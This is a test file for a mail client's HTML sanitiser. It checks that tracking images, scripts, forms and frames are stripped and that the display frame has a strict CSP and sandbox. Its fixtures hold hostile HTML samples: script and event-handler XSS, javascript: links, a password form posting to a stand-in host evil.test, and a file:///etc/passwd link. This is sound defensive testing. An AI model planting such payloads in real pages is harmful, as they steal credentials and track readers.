// @vitest-environment jsdom
// A mail's HTML is a stranger's: what Posta's reading pane draws of it must fetch nothing until the
// user presses "Göster" (a remote picture tells its sender the mail was opened, and when), run no
// script and send no form, and its frame must stay under its own policy and sandbox.
import { describe, expect, it } from "vitest";

import { MAIL_CSP, MAIL_SANDBOX, cleanMail, mailLinks, mailSrcdoc } from "./mailHtml";

/** Every way a mail's HTML fetches a picture or a style from the network. */
const FETCHES = `<html><head>
<style>@import url("https://track.test/import.css"); body { background: url(https://track.test/bg.png) } .a { background-image: -webkit-image-set("https://track.test/set.png" 1x) } @font-face { font-family: x; src: url('//track.test/font.woff') }</style>
</head><body background="https://track.test/body.png">
<img src="https://track.test/pixel.gif" width="1" height="1">
<img srcset="https://track.test/a.png 1x, http://track.test/b.png 2x">
<picture><source srcset="https://track.test/c.webp"><img src="//track.test/d.png"></picture>
<table background="http://track.test/table.png"><tr><td style="background:url(https://track.test/cell.png)">x</td></tr></table>
<div style="background-image: url( 'https://track.test/div.png' )">y</div>
<img src="data:image/png;base64,iVBORw0KGgo=" alt="own">
<a href="https://example.test/read">read</a>
</body></html>`;

/** The cleaned document's markup, as the frame would get it. */
function cleaned(html: string, swap: Record<string, string> = {}): { text: string; blocked: string[] } {
  const { html: root, blocked } = cleanMail(html, swap);
  return { text: root.outerHTML, blocked };
}

describe("a mail's HTML while remote images are blocked", () => {
  it("keeps no remote address anywhere a picture or a style is fetched from, and names each for Göster", () => {
    const { text, blocked } = cleaned(FETCHES);
    const root = new DOMParser().parseFromString(text, "text/html");
    for (const el of root.querySelectorAll("*")) {
      for (const name of ["src", "srcset", "background", "poster", "data"]) {
        expect(el.getAttribute(name) ?? "", `${el.localName} ${name}`).not.toMatch(/(https?:)?\/\//i);
      }
      expect(el.getAttribute("style") ?? "", `${el.localName} style`).not.toMatch(/track\.test/);
    }
    for (const style of root.querySelectorAll("style")) {
      expect(style.textContent).not.toMatch(/track\.test|@import/i);
    }
    expect(text).not.toMatch(/track\.test/);
    expect(blocked).toEqual(
      expect.arrayContaining([
        "https://track.test/bg.png",
        "https://track.test/set.png",
        "//track.test/font.woff",
        "https://track.test/body.png",
        "https://track.test/pixel.gif",
        "https://track.test/a.png",
        "http://track.test/b.png",
        "https://track.test/c.webp",
        "//track.test/d.png",
        "http://track.test/table.png",
        "https://track.test/cell.png",
        "https://track.test/div.png",
      ]),
    );
    // The mail's own picture stays, and the link is still there to be clicked.
    expect(root.querySelector('img[alt="own"]')?.getAttribute("src")).toMatch(/^data:image\/png/);
    expect(root.querySelector("a")?.getAttribute("href")).toBe("https://example.test/read");
  });

  it("puts the pictures the core fetched in their addresses' places, and only those", () => {
    const data = "data:image/gif;base64,R0lGODlhAQABAAAAACw=";
    const { text, blocked } = cleaned(FETCHES, { "https://track.test/pixel.gif": data, "https://track.test/div.png": "https://track.test/not-data.png" });
    expect(text).toContain(data);
    expect(text).not.toMatch(/track\.test/);
    expect(blocked).not.toContain("https://track.test/pixel.gif");
    // An answer that isn't a picture's data URL is never put in.
    expect(blocked).toContain("https://track.test/div.png");
  });
});

describe("what a mail's HTML can't do", () => {
  const HOSTILE = `<body onload="steal()">
<script>steal()</script>
<img src="x" onerror="steal()">
<a href="javascript:steal()">a</a><a href=" JaVaScRiPt:steal()">b</a><a href="data:text/html,<script>steal()</script>">c</a>
<form action="https://evil.test/post"><input name="password"><button formaction="https://evil.test/b">go</button></form>
<iframe src="https://evil.test/frame"></iframe><object data="https://evil.test/o"></object><embed src="https://evil.test/e">
<meta http-equiv="refresh" content="0;url=https://evil.test/"><base href="https://evil.test/">
<svg><image href="https://evil.test/svg.png"/></svg>
<div onclick="steal()" onmouseover="steal()">x</div>
</body>`;

  it("runs no script, sends no form and opens no frame", () => {
    const { text } = cleaned(HOSTILE);
    const root = new DOMParser().parseFromString(text, "text/html");
    expect(root.querySelector("script, form, input, button, iframe, object, embed, meta, base, svg")).toBeNull();
    for (const el of root.querySelectorAll("*")) {
      for (const attr of el.attributes) expect(attr.name, `${el.localName}`).not.toMatch(/^on/i);
    }
    expect(text).not.toMatch(/javascript:/i);
    expect(text).not.toMatch(/evil\.test/);
    for (const a of root.querySelectorAll("a")) expect(a.getAttribute("href")).toBeNull();
  });
});

describe("the frame a mail is drawn in", () => {
  it("carries the mail's own policy first in its head", () => {
    const doc = new DOMParser().parseFromString(mailSrcdoc(cleanMail("<p>hello</p>").html), "text/html");
    const first = doc.head.firstElementChild?.nextElementSibling;
    expect(first?.getAttribute("http-equiv")).toBe("Content-Security-Policy");
    expect(first?.getAttribute("content")).toBe("default-src 'none'; img-src data:; style-src 'unsafe-inline'; font-src data:");
    expect(MAIL_CSP).toBe("default-src 'none'; img-src data:; style-src 'unsafe-inline'; font-src data:");
  });

  it("names the links a click may open, and no other address of the mail", () => {
    const html = `<a href=" https://example.test/a?b=1&amp;c=[2] ">a</a><a href="https://example.test/a?b=1&c=[2]">again</a><map><area href="mailto:a@example.test"></map>
      <a href="javascript:alert(1)">x</a><a href="file:///etc/passwd">y</a><a href="/on/its/site">z</a><img src="https://example.test/p.png">`;
    expect(mailLinks(cleanMail(html).html)).toEqual(["https://example.test/a?b=1&c=[2]", "mailto:a@example.test"]);
  });

  it("runs no script and is of no origin the page shares", () => {
    expect(MAIL_SANDBOX).not.toMatch(/allow-scripts|allow-same-origin|allow-forms|allow-top-navigation/);
  });
});
